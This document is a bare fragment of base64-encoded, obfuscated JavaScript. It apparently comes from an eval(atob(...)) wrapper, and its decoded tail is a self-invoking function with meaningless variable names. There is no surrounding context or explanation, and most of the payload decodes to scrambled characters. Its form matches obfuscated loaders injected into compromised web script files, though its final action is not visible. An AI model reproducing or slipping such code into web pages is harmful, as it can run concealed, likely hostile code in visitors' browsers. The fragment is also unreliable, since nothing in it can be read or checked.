kVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
